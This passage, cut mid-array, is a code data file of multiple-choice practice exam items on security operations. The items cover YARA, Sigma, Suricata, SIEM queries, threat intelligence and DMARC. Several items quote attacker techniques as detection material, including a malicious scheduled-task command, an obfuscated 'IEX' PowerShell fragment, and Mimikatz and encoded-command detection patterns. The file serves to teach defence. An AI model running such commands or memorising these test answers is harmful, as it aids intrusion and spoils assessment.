    answer: 'Enterprise software appears on hundreds of hosts, whereas targeted implants appear on 1–3 hosts.',
    distractors: [
      'Targeted APT persistence always installs simultaneously on 100% of domain laptops.',
      'Sorting by most-frequent items highlights bespoke attacker web shells at row one.',
      'Long-tail stacking encrypts Windows Task Scheduler XML files automatically.',
    ],
    rationale: 'Legitimate IT agents (SCCM, CrowdStrike, OneDrive, ChromeUpdater) cluster at the high-frequency head (`500–2,000` hosts), while attacker-created scheduled tasks (`schtasks /create` in `C:\\Users\\Public`) stand out starkly in the `count = 1–3` long tail.',
    wrongReasons: [
      'noisy worm/ransomware detonation may spread widely, but stealthy APT persistence deliberately stays on a handful of footholds.',
      'sorting descending puts ubiquitous OS tasks (`GoogleUpdate`) at the top and buries rare attacker artifacts at the bottom.',
      'analytic frequency aggregation in a SIEM queries read-only telemetry without modifying host XML files.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Dark-web monitoring surfaces a fresh paste containing `45` employee corporate email addresses paired with plaintext passwords stolen via a personal home-PC infostealer (`RedLine/Lumma`) where employees reused work passwords. What immediate control sequence mitigates this credential exposure?',
    answer: 'Force password resets, revoke active sessions, and verify phishing-resistant MFA on all 45 accounts.',
    distractors: [
      'Wait until the next 90-day scheduled password rotation window.',
      'Block TCP port 25 outbound on internal print servers only.',
      'Recompile the public marketing website CSS bundle.',
    ],
    rationale: 'Infostealer logs harvested from home browsers frequently include valid SSO cookies and reused corporate passwords; immediately expiring passwords, revoking session/refresh tokens, auditing recent logins, and enforcing MFA neutralizes credential-stuffing takeover.',
    wrongReasons: [
      'waiting weeks leaves active stolen credentials and session tokens usable by Initial Access Brokers today.',
      'print-server SMTP rules have zero bearing on employee SSO/VPN takeover via leaked credentials.',
      'marketing website stylesheets are unrelated to employee identity compromise.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'In MITRE ATT&CK, an attacker modifies `HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run` so their beacon relaunches after every user login or reboot. Which ATT&CK Tactic does this Registry Run Key modification satisfy?',
    answer: 'Persistence (`T1547.001` Boot or Logon Autostart Execution).',
    distractors: [
      'Reconnaissance (`T1595` Active Scanning).',
      'Exfiltration (`T1048` Exfiltration Over Alternative Protocol).',
      'Collection (`T1113` Screen Capture).',
    ],
    rationale: 'Adding an entry to `Run` / `RunOnce` or Startup folders ensures adversary code survives logoffs and system restarts, mapping squarely to the **Persistence** tactic (`T1547.001`).',
    wrongReasons: [
      'Active Scanning (`T1595`) probes external targets prior to initial compromise.',
      'Exfiltration (`T1048`) transfers stolen data out of the network rather than maintaining reboot survival.',
      'Screen Capture (`T1113`) photographs desktop contents rather than registering autostart keys.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'A commercial threat feed injected `12,000` unvetted IP indicators into the SIEM, causing `480` false-positive alerts per day when CDN shared IPs (`Cloudflare / Fastly`) were flagged as malicious C2s. Which TIP curation practice fixes this operational failure?',
    answer: 'Apply confidence scoring, indicator TTL aging, and shared-CDN allowlist enrichment.',
    distractors: [
      'Auto-block every IP in the raw feed at the core BGP router with infinite TTL.',
      'Delete all behavioral ATT&CK rules and rely solely on unaged IP feeds.',
      'Disable SIEM alerting across all HTTP and DNS log sources permanently.',
    ],
    rationale: 'Ephemeral cloud/CDN IPs host thousands of benign sites alongside short-lived attacker proxies; mature TIP pipelines score source confidence, cross-check passive DNS/ASN shared-hosting lists, and expire stale IP indicators via short TTLs (e.g., 7–14 days).',
    wrongReasons: [
      'auto-blocking shared Cloudflare/Fastly anycast IPs indefinitely causes massive self-inflicted SaaS outages.',
      'abandoning behavioral TTP rules for noisy unaged IP lists moves detection to the weakest tier of the Pyramid.',
      'turning off HTTP and DNS detections eliminates false positives only by blinding the SOC to real intrusions.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'What is the primary operational output at the conclusion of a successful proactive threat hunt that uncovered an previously unalerted `wmic /node:` lateral movement pattern?',
    answer: 'Convert the validated hunt query into an automated SIEM/EDR detection rule (plus IR handoff).',
    distractors: [
      'Archive the notebook privately so no future analyst repeats the query.',
      'Lower firewall logging levels to conserve daily EPS license quota.',
      'Mark the compromised servers as false positives to keep MTTR low.',
    ],
    rationale: 'When a threat hunt confirms live adversary activity, the hunter immediately hands off compromised hosts to Incident Response AND codifies the hunt analytics into continuous automated SIEM/EDR detections so the SOC catches any recurrence automatically.',
    wrongReasons: [
      'siloing successful hunt logic leaves the enterprise blind the next time an attacker uses the exact same WMI TTP.',
      'reducing logging degrades visibility right after confirming an unmonitored lateral-movement blind spot.',
      'misclassifying real compromises as false positives falsifies metrics and leaves an active intruder inside the network.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.3', practiceId: S2, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Which public framework maintained by MITRE maps defensive countermeasures—such as Decoy Credentials, Process Termination, and Execution Isolation—directly against adversary ATT&CK techniques in a knowledge graph?',
    answer: 'MITRE D3FEND.',
    distractors: [
      'OWASP ASVS Web Checklist.',
      'PCI DSS Merchant Questionnaire A.',
      'IEEE 802.3af Power-over-Ethernet Standard.',
    ],
    rationale: 'MITRE D3FEND is the complementary defensive knowledge graph cataloging countermeasure techniques (`Harden`, `Detect`, `Isolate`, `Deceive`, `Evict`) linked via digital-artifact ontology to MITRE ATT&CK offensive techniques.',
    wrongReasons: [
      'OWASP ASVS defines web application security verification requirements rather than MITRE\'s defensive countermeasure ontology.',
      'PCI DSS SAQ-A governs e-commerce cardholder compliance scope rather than ATT&CK artifact countermeasure graphs.',
      'IEEE 802.3af specifies electrical Ethernet PoE delivery.',
    ],
  },

  // ================= CYSA1.4 (20 items) =================
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A detection engineer writes the YARA condition `uint16(0) == 0x5A4D and filesize < 500KB and 2 of ($s*)`. Why does `uint16(0)` compare against `0x5A4D` rather than `0x4D5A` when matching Windows `MZ` executables?',
    answer: '`uint16(0)` reads two bytes at offset 0 in little-endian byte order (`4D 5A` -> `0x5A4D`).',
    distractors: [
      'Windows 11 reversed PE headers to start with ASCII `ZM` on disk.',
      '`0x5A4D` is the magic header for Linux ELF binaries rather than Windows PEs.',
      'YARA XORs every file header with `0xFF` before evaluating conditions.',
    ],
    rationale: 'On disk, a Windows PE starts with ASCII `M` (`0x4D` at offset 0) followed by `Z` (`0x5A` at offset 1); YARA\'s `uint16(offset)` interprets multi-byte integers as little-endian (`least-significant byte first`), yielding `0x5A4D` (`uint16be(0)` would equal `0x4D5A`).',
    wrongReasons: [
      'Windows PE files still begin with `4D 5A` (`MZ`) on disk; only little-endian 16-bit integer interpretation flips byte significance.',
      'Linux ELF binaries begin with four bytes `7F 45 4C 46` (`0x464C457F` as `uint32(0)`).',
      'YARA never XOR-mutates input buffers unless an explicit `xor` string modifier is specified.',
    ],
    verify: () => Buffer.from([0x4d, 0x5a]).readUInt16LE(0) === 0x5a4d,
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A Sigma rule defines `selection_img` (`Image|endswith: \'\\schtasks.exe\'`), `selection_cli` (`CommandLine|contains: \'/create\'`), and `filter_tanium` (`ParentImage: \'C:\\Program Files\\Tanium\\TaniumClient.exe\'`), with `condition: selection_img and selection_cli and not filter_tanium`. Which event triggers an alert?',
    answer: '`cmd.exe` running `schtasks.exe /create /tn Updater /tr C:\\Temp\\a.exe`.',
    distractors: [
      '`C:\\Program Files\\Tanium\\TaniumClient.exe` running `schtasks.exe /create /tn PatchCheck`.',
      '`powershell.exe` running `schtasks.exe /query /fo LIST /v` with no `/create`.',
      '`cmd.exe` running `ipconfig.exe /all` with no `schtasks.exe` binary.',
    ],
    rationale: '`cmd.exe` launching `schtasks.exe /create ...` satisfies both `selection_img` (`true`) and `selection_cli` (`true`), while `filter_tanium` evaluates to `false` (`not false = true`), firing the detection.',
    wrongReasons: [
      'when `ParentImage` matches `TaniumClient.exe`, `not filter_tanium` evaluates to `false`, suppressing the benign admin task.',
      '`schtasks.exe /query` lacks `/create`, so `selection_cli` is `false` and the rule does not fire.',
      '`ipconfig.exe` fails both `selection_img` and `selection_cli`.',
    ],
    verify: () => (true && true && !false) === true && (true && true && !true) === false,
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Last month a SIEM correlation rule generated `60` True Positive incidents and `180` False Positive tickets. After adding parent-process exclusions, it generated `60` True Positives and `15` False Positives. By how many percentage points did Alert Precision improve?',
    answer: '55 percentage points (from 25.0% precision up to 80.0% precision).',
    distractors: [
      '20 percentage points (from 60.0% precision up to 80.0% precision).',
      '42 percentage points (from 33.3% precision up to 75.3% precision).',
      '65 percentage points (from 25.0% precision up to 90.0% precision).',
    ],
    rationale: 'Baseline precision = `60 / (60 + 180) = 60 / 240 = 25.0%`; tuned precision = `60 / (60 + 15) = 60 / 75 = 80.0%`, an improvement of `80.0 - 25.0 = 55` percentage points with zero loss of True Positives.',
    wrongReasons: [
      '60.0% confuses raw True Positive count (`60`) with a percentage denominator.',
      '`60 / 180 = 33.3%` divides TP by FP instead of total alerts `(TP + FP)`.',
      '`60 / 75` equals `80.0%` rather than `90.0%` (`90%` would require ~6.7 FPs).',
    ],
    verify: () => (60 / (60 + 15)) * 100 - (60 / (60 + 180)) * 100 === 55,
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Examine the Suricata rule: `alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"ET MALWARE Suspicious Checkin"; flow:established,to_server; http.uri; content:"/gate.php?id="; nocase; sid:2049101; rev:2;)`. What traffic triggers this signature?',
    answer: 'An outbound established HTTP request from an internal host whose URI contains `/gate.php?id=` (case-insensitive).',
    distractors: [
      'An inbound TCP SYN scan from an external host targeting internal port 22.',
      'An internal DNS UDP response containing `gate.php` in an MX record.',
      'Any outbound HTTPS TLS 1.3 session without proxy decryption.',
    ],
    rationale: '`alert http $HOME_NET any -> $EXTERNAL_NET any` with `flow:established,to_server` and `http.uri; content:"/gate.php?id="; nocase;` matches established outbound cleartext/decrypted HTTP requests whose URI contains `/gate.php?id=` regardless of letter case.',
    wrongReasons: [
      'direction is `$HOME_NET -> $EXTERNAL_NET` (outbound), not `$EXTERNAL_NET -> $HOME_NET` on SSH.',
      'protocol keyword `http` with sticky buffer `http.uri` inspects HTTP URIs rather than UDP DNS MX records.',
      'uninspected end-to-end TLS 1.3 encrypts the HTTP URI, so `http.uri` cannot match without TLS offload/inspection.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'evaluate',
    prompt: 'A SOC builds a SOAR playbook for phishing alerts. Which step should run AUTOMATICALLY without waiting for human sign-off, and which step should pause at a **human-in-the-loop** approval gate?',
    answer: 'Auto-enrich URLs/hashes and quarantine confirmed spam; gate disabling VIP/production service accounts.',
    distractors: [
      'Gate VirusTotal hash lookups; auto-format Domain Controller disks immediately.',
      'Auto-notify external news media; gate parsing email MIME headers.',
      'Gate GeoIP enrichment; auto-revoke the root CA private key on first alert.',
    ],
    rationale: 'Read-only enrichment (WHOIS, passive DNS, sandbox detonation, sender reputation) and low-blast-radius mailbox quarantine are safe to run in seconds automatically, whereas high-blast-radius actions (disabling prod service accounts, isolating DB clusters) require analyst verification.',
    wrongReasons: [
      'gating harmless lookups slows MTTA while auto-wiping Domain Controllers creates catastrophic outage risk.',
      'external PR/media communications require Legal/Executive review, while MIME parsing is safe automation.',
      'revoking an enterprise Root CA breaks PKI trust organization-wide and must never trigger automatically.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'In Splunk SPL, an analyst runs: `index=winsec EventCode=4625 | bucket _time span=5m | stats count dc(TargetUserName) as unique_users by _time, src_ip | where count >= 30 AND unique_users >= 25`. What threat behavior does this query specifically isolate?',
    answer: 'Password spraying from one `src_ip` across 25+ distinct usernames within 5 minutes.',
    distractors: [
      'Single-user forgotten-password typos (`unique_users == 1`) from a laptop.',
      'Successful Kerberos ticket renewals (`EventCode=4769`) across domain servers.',
      'SQL injection union queries inside IIS web application logs.',
    ],
    rationale: 'Filtering `EventCode=4625` (failed logons) in 5-minute buckets where a single `src_ip` hits `>= 25` distinct `TargetUserName` values (`dc(TargetUserName)`) cleanly separates horizontal password spraying from a single user mistyping their own password 30 times.',
    wrongReasons: [
      'a single user mistyping their password produces `unique_users = 1`, which fails `unique_users >= 25`.',
      '`EventCode=4625` captures failed logons rather than Kerberos TGS service ticket requests (`4769`).',
      'Windows Security Event 4625 records OS authentication failures rather than web SQLi strings.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'In Microsoft Sentinel KQL, an analyst writes: `SigninLogs | where ResultType == 0 | summarize countries = dcount(Location), list = make_set(Location) by UserPrincipalName, bin(TimeGenerated, 1h) | where countries >= 2`. Which false-positive source MUST be filtered before paging on-call?',
    answer: 'Corporate split-tunnel VPN / cloud SWG egress IPs geolocating to another country.',
    distractors: [
      'Local keyboard Caps-Lock password failures (`ResultType == 50126`).',
      'Offline air-gapped BIOS firmware password prompts.',
      'Internal Layer 2 ARP requests within the same office floor.',
    ],
    rationale: '`ResultType == 0` filters *successful* Entra ID sign-ins from `>= 2` countries within 1 hour (Impossible Travel); corporate SASE/SWG proxies (Zscaler/Netskope) or known VPN concentrators routinely egress in regional hubs, so excluding known corporate egress CIDRs/ASNs prevents alert storms.',
    wrongReasons: [
      'failed password attempts have non-zero `ResultType` (`50126`) and are already excluded by `ResultType == 0`.',
      'BIOS pre-boot passwords never emit cloud `SigninLogs` events.',
      'Layer 2 ARP traffic never appears in cloud identity `SigninLogs`.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'A YARA author includes `$s1 = "Invoke-Mimikatz" ascii wide nocase` in a memory-hunting rule. Why is the `wide` modifier essential on Windows endpoints?',
    answer: 'Windows `.NET` and Win32 `UTF-16LE` APIs store strings interleaved with null bytes (`I\\x00n\\x00...`).',
    distractors: [
      'It widens network capture snaplen from 96 bytes to 65,535 bytes.',
      'It allows YARA to scan files larger than 4 GB on FAT32 drives.',
      'It automatically decompresses password-protected 7-Zip archives.',
    ],
    rationale: 'Windows native Unicode (`UTF-16LE`) encodes each ASCII character across two bytes (`char + 0x00`); without `wide`, a pure `ascii` YARA string misses UTF-16 strings in PowerShell/.NET process memory and PE resources.',
    wrongReasons: [
      'packet snaplen is a `tcpdump`/pcap capture setting unrelated to YARA string encoding modifiers.',
      'file-size limits are unrelated to `wide` 2-byte character encoding.',
      'YARA does not brute-force or decrypt encrypted 7-Zip containers via `wide`.',
    ],
    verify: () => Buffer.from('MZ', 'utf16le').length === 4 && Buffer.from('MZ', 'utf16le')[1] === 0x00,
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'What is the key operational difference between Snort/Suricata running in **IDS mode** (passive TAP/SPAN) versus **IPS mode** (inline)?',
    answer: 'IDS alerts passively (and may send TCP RSTs); inline IPS drops malicious packets before delivery.',
    distractors: [
      'IDS blocks encrypted zero-day packets inline; IPS only writes daily CSV summaries.',
      'IDS requires two inline bridge NICs; IPS runs exclusively on offline `.pcap` files.',
      'IDS patches vulnerable servers automatically; IPS manages Active Directory GPOs.',
    ],
    rationale: 'An out-of-band IDS receives a copy of wire traffic via TAP/SPAN so it alerts without blocking the original packet in flight, whereas an inline IPS sits directly in the forwarding path (`drop` / `reject` actions) and must be tuned carefully so false positives do not drop production traffic.',
    wrongReasons: [
      'this reverses IDS (passive alerting) and IPS (inline packet prevention).',
      'inline IPS bridges traffic across two forwarding interfaces (or virtual bump-in-the-wire), whereas passive IDS uses one monitor interface.',
      'neither NIDS nor NIPS installs OS patches or edits Active Directory Group Policy.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A regex-based SIEM rule `CommandLine =~ /powershell.*-e\\s+[A-Za-z0-9+\\/=]{20,}/i` misses an attacker who ran `powershell.exe -EncodedCommand SUVY...` and another who used `/enc` with slash syntax. How should the detection engineer harden this rule?',
    answer: 'Match all valid PowerShell parameter prefixes (`[-/](?:e|ec|en|enc|enco|encodedcommand)\\b`) plus Event 4104.',
    distractors: [
      'Match only exact case-sensitive `-EncodedCommand` with two spaces.',
      'Alert only when `powershell.exe` is renamed to `calc.exe` in `System32`.',
      'Remove command-line matching and check file creation dates before 2015.',
    ],
    rationale: 'PowerShell accepts both `-` and `/` switch prefixes and any unambiguous prefix of `-EncodedCommand` (`-e`, `-en`, `-enc`, `-enco`, etc.) plus `-ec`; pairing prefix-complete regexes with Event ID 4104 Script Block Logging closes trivial flag-shortening bypasses.',
    wrongReasons: [
      'case-sensitive exact `-EncodedCommand` misses `-enc`, `-e`, `-EN`, and `/enc` variants.',
      'attackers routinely invoke native `powershell.exe` in place without renaming it to `calc.exe`.',
      'file creation dates of `powershell.exe` never distinguish benign vs obfuscated runtime invocations.',
    ],
    verify: () => /^[-/](?:e|ec|en|enc|enco|encodedcommand)\b/i.test('/enc') && /^[-/](?:e|ec|en|enc|enco|encodedcommand)\b/i.test('-e'),
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'A SOC measures a ransomware-precursor rule across `1,000` labeled test traces (`50` real attacks, `950` benign admin runs). The rule catches `45` real attacks (`TP = 45`, `FN = 5`) and flags `15` benign runs (`FP = 15`, `TN = 935`). What are the rule\'s **Recall (True Positive Rate)** and **Precision**?',
    answer: 'Recall is 90.0% and Precision is 75.0%.',
    distractors: [
      'Recall is 75.0% and Precision is 90.0%.',
      'Recall is 98.4% and Precision is 45.0%.',
      'Recall is 90.0% and Precision is 98.0%.',
    ],
    rationale: '`Recall (Sensitivity / TPR) = TP / (TP + FN) = 45 / (45 + 5) = 45 / 50 = 90.0%`; `Precision = TP / (TP + FP) = 45 / (45 + 15) = 45 / 60 = 75.0%`.',
    wrongReasons: [
      '75.0% and 90.0% swap the definitions of Recall (`TP / [TP + FN]`) and Precision (`TP / [TP + FP]`).',
      '98.4% computes Specificity (`TN / [TN + FP] = 935 / 950`), not Recall or Precision.',
      '98.0% computes overall Accuracy (`[45 + 935] / 1000 = 98.0%`), which is inflated by class imbalance.',
    ],
    verify: () => 45 / (45 + 5) === 0.90 && 45 / (45 + 15) === 0.75,
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'User and Entity Behavior Analytics (UEBA) flags a senior DBA at risk score `94/100` even though zero static signature rules fired: she queried three HR salary tables she had never touched in four years at `02:40` local time before badge-resignation week. How did UEBA catch this?',
    answer: 'Peer-group and historical behavioral baseline deviation modeling.',
    distractors: [
      'Matching a known Metasploit shellcode byte sequence in network packets.',
      'Checking the DBA\'s IP against a public spamhaus RBL blocklist.',
      'Scanning the database server for missing RHEL kernel RPM patches.',
    ],
    rationale: 'Insiders using their own legitimate credentials trigger zero exploit or malware signatures; UEBA profiles per-user and peer-group norms (time-of-day, accessed tables, query row volume) and aggregates subtle anomalies into an actionable risk score.',
    wrongReasons: [
      'authorized SQL `SELECT` queries over valid DBA sessions contain zero Metasploit exploit shellcode.',
      'internal workstation IPs never appear on external email spam blocklists.',
      'OS kernel patch scans measure vulnerability state rather than authorized user data-access anomalies.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'When tuning a Suricata rule that fires `4,000` times per hour solely when the internal vulnerability scanner (`10.99.0.15`) scans corporate subnets, which narrowest tuning action preserves detection for every other host?',
    answer: 'Add a `suppress` / `pass` filter scoped strictly to source `10.99.0.15` during verified scan windows.',
    distractors: [
      'Disable the entire exploit rule category globally across all sensors.',
      'Turn off Suricata stream reassembly on all internal VLANs.',
      'Allow `10.99.0.15` unrestricted Domain Admin login rights everywhere.',
    ],
    rationale: 'Scoping a threshold/suppression rule (`suppress gen_id 1, sig_id ..., track by_src, ip 10.99.0.15`) silences expected noise from the authorized scanner IP while keeping 100% detection coverage if any other internal or external IP launches the exploit.',
    wrongReasons: [
      'disabling the entire rule category blinds the SOC if an actual attacker launches those exploits from another host.',
      'disabling TCP stream reassembly lets attackers evade NIDS inspection via trivial packet segmentation.',
      'granting Domain Admin privileges increases blast radius if the scanner is compromised and does not stop NIDS alerts.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A SOAR platform receives `320` separate EDR and firewall alerts within 90 seconds all tied to the same laptop hostname `ENG-LT-07` and parent process tree. Which SOAR capability prevents creating 320 separate analyst tickets?',
    answer: 'Alert deduplication, case grouping, and entity correlation.',
    distractors: [
      'Round-robin ticket assignment across 320 external contractors.',
      'Disabling EDR telemetry automatically whenever `> 5` alerts fire.',
      'Converting every alert into an ungrouped raw email notification.',
    ],
    rationale: 'SOAR case aggregation / alert grouping correlates related alerts sharing key entities (`hostname`, `user`, `process_guid`, `src_ip`) within a sliding time window into a single unified incident case timeline, preventing queue flooding.',
    wrongReasons: [
      'splitting 320 fragments of one attack across separate analysts destroys situational context and wastes hours.',
      'shutting off EDR during high-alert bursts blinds responders at the exact moment an active attack unfolds.',
      'raw email storms worsen alert fatigue without deduplicating correlated artifacts.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Which open File Integrity Monitoring (FIM) / host-IDS capability alerts when `/etc/passwd`, `/etc/sudoers`, or `C:\\Windows\\System32\\drivers\\etc\\hosts` changes cryptographic hash unexpectedly outside a CAB window?',
    answer: 'Cryptographic hash baseline monitoring (e.g., Wazuh/OSSEC/AIDE/Tripwire).',
    distractors: [
      'BGP Autonomous System Path Prepending.',
      'Dynamic Host Configuration Protocol Snooping.',
      'HTTP Strict-Transport-Security (`HSTS`) browser pinning.',
    ],
    rationale: 'File Integrity Monitoring (FIM) agents compute SHA-256 hashes, permissions, owner UIDs, and inodes on sensitive system/config files (required by PCI DSS Req. 11.5) and alert immediately upon unauthorized modification.',
    wrongReasons: [
      'BGP AS-Path prepending steers inter-domain internet routing rather than auditing local `/etc/sudoers` hashes.',
      'DHCP snooping blocks rogue Layer 2 DHCP servers rather than monitoring filesystem modifications.',
      'HSTS instructs web browsers to enforce HTTPS rather than tracking server config file hashes.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'An attacker bypasses a naive SIEM rule (`ProcessName == "mimikatz.exe"`) by renaming the binary to `notepad_helper.exe`. Which Sysmon Event ID 1 field catches `mimikatz.exe` even when its filename on disk is renamed?',
    answer: '`OriginalFileName` from the PE `VERSIONINFO` resource header (plus `IMPHASH`).',
    distractors: [
      'Parent directory drive letter (`C:`).',
      'Terminal session ID (`SessionId == 1`).',
      'Process ID (`ProcessId == 4096`).',
    ],
    rationale: 'Sysmon parses the internal PE `VERSIONINFO` header into `OriginalFileName` (e.g., `mimikatz.exe`, `rubeus.exe`, `psexesvc.exe`, `certutil.exe`) alongside `IMPHASH`, catching lazily renamed LOLBins and offensive tools immediately.',
    wrongReasons: [
      'nearly every legitimate Windows process runs from drive `C:`, offering zero discriminative signal.',
      '`SessionId == 1` simply denotes the first interactive user desktop session.',
      'Windows assigns `ProcessId` numbers dynamically on every execution.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Before promoting a newly authored Sigma rule into auto-paging Tier-1 production, a detection engineer runs it in silent **audit / canary mode** for 72 hours. What is the primary purpose of this stage?',
    answer: 'Measure real-world alert volume and tune benign false positives before paging analysts.',
    distractors: [
      'Give active threat actors a 72-hour grace window before logging starts.',
      'Allow SIEM indexers to delete historical Windows Security logs.',
      'Bypass version-control peer review for detection-as-code repositories.',
    ],
    rationale: 'Canary / silent staging logs matches to a tuning dashboard without paging on-call, letting engineers spot unexpected enterprise admin scripts, calculate Precision, and add targeted exclusions so Tier-1 trust stays high.',
    wrongReasons: [
      'raw telemetry is still ingested and searchable during canary staging; only noisy paging is held until validated.',
      'canary rule testing queries existing indices non-destructively without deleting logs.',
      'Detection-as-Code CI pipelines pair peer review and unit tests *with* canary validation rather than bypassing review.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Which tool translates a vendor-neutral Sigma YAML rule into target queries such as Splunk SPL, Microsoft Sentinel KQL, or Elastic Lucene/EQL?',
    answer: '`sigma-cli` (`pySigma` compiler pipeline).',
    distractors: [
      '`sqlmap` automated database injection tool.',
      '`gobuster` web directory brute-forcing scanner.',
      '`aircrack-ng` 802.11 WPA handshake cracker.',
    ],
    rationale: '`sigma-cli` (built on `pySigma` backend + field-mapping pipelines) compiles portable Sigma YAML detections into concrete SIEM query languages for CI/CD Detection-as-Code deployment.',
    wrongReasons: [
      '`sqlmap` is an offensive SQL injection testing utility unrelated to compiling SIEM rules.',
      '`gobuster` enumerates hidden web URIs and subdomains rather than translating Sigma YAML.',
      '`aircrack-ng` audits Wi-Fi captures rather than compiling SIEM correlation queries.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'An attacker Splits a malicious PowerShell string across environment variables (`$a="IEX"; $b="(New-Obj"+"ect...)"; & $a $b`) so static command-line regexes miss it. Which Windows security interface allows EDR/AV engines to inspect the final reassembled buffer right before `powershell.exe` executes it?',
    answer: 'Antimalware Scan Interface (`AMSI` — `amsi.dll`).',
    distractors: [
      'Simple Network Management Protocol (`SNMPv2c`).',
      'Volume Shadow Copy Service (`VSSAdmin`).',
      'Extensible Authentication Protocol (`EAP-TLS`).',
    ],
    rationale: 'Windows Antimalware Scan Interface (`AMSI`) hooks directly into scripting runtimes (PowerShell, VBScript, JScript, VBA macros, .NET `Assembly.Load`) *after* string concatenation/Base64/XOR deobfuscation, handing the plaintext buffer to the registered EDR/AV engine (and Event 4104).',
    wrongReasons: [
      'SNMP polls network device MIB counters and has zero integration with host scripting engines.',
      'VSS manages block-level disk snapshots rather than runtime script deobfuscation.',
      'EAP-TLS authenticates 802.1X wired/wireless network ports rather than inspecting PowerShell buffers.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.4', practiceId: S2, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A SOC tracks a multi-stage correlation rule: `Stage 1` (external phishing attachment opened) -> within `15m` -> `Stage 2` (outbound connection to uncategorized domain) -> within `10m` -> `Stage 3` (`lsass.exe` memory read on same `host_id`). Why does multi-stage chaining outperform alerting on Stage 2 alone?',
    answer: 'Chaining across Kill Chain / ATT&CK stages slashes false positives while elevating true compromises.',
    distractors: [
      'It eliminates the need to ingest endpoint logs from workstations.',
      'It increases alert volume by 10x so analysts close more tickets.',
      'It delays all log ingestion by 25 minutes across the enterprise.',
    ],
    rationale: 'Employees visit uncategorized domains thousands of times daily (noisy in isolation), but correlating macro/attachment execution + novel egress + credential access on the *same* `host_id` within 25 minutes produces a near-100%-precision critical incident.',
    wrongReasons: [
      'Stages 1 and 3 explicitly require endpoint telemetry (`host_id`) joined with network proxy logs.',
      'multi-stage state correlation dramatically *reduces* noisy single-event alerts rather than inflating volume.',
      'events stream in real time while the correlation engine maintains lightweight in-memory state windows.',
    ],
  },

  // ================= CYSA1.5 (19 items) =================
  {
    chapter: 1, topicId: 'CYSA1.5', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'A company publishes `v=spf1 ip4:198.51.100.0/24 include:_spf.google.com -all` and enables DKIM, yet customers still receive phishing emails displaying `From: ceo@company.com` sent from `bounce@attacker-mailer.org`. Which record is missing or set too permissively?',
    answer: 'A DMARC `_dmarc.company.com` TXT record enforcing alignment with `p=reject` (or `p=quarantine`).',
    distractors: [
      'An MX record pointing priority `10` to the backup mail gateway.',
      'A reverse DNS `PTR` record for internal workstation DHCP subnets.',
      'An `CAA` record restricting Let\'s Encrypt wildcard certificates.',
    ],
    rationale: 'SPF validates only the envelope `Return-Path` (`attacker-mailer.org`), which the attacker controls! **DMARC** checks whether the visible RFC 5322 `From:` domain (`company.com`) aligns with the authenticated SPF or DKIM `d=` domain, rejecting spoofed display domains when `p=reject`.',
    wrongReasons: [
      'MX records route inbound mail to `company.com` and have zero effect on third parties receiving spoofed mail.',
      'internal DHCP PTR records do not authenticate outbound external email headers.',
      'DNS `CAA` governs TLS certificate issuance rather than SMTP sender alignment.',
    ],
  },
  {
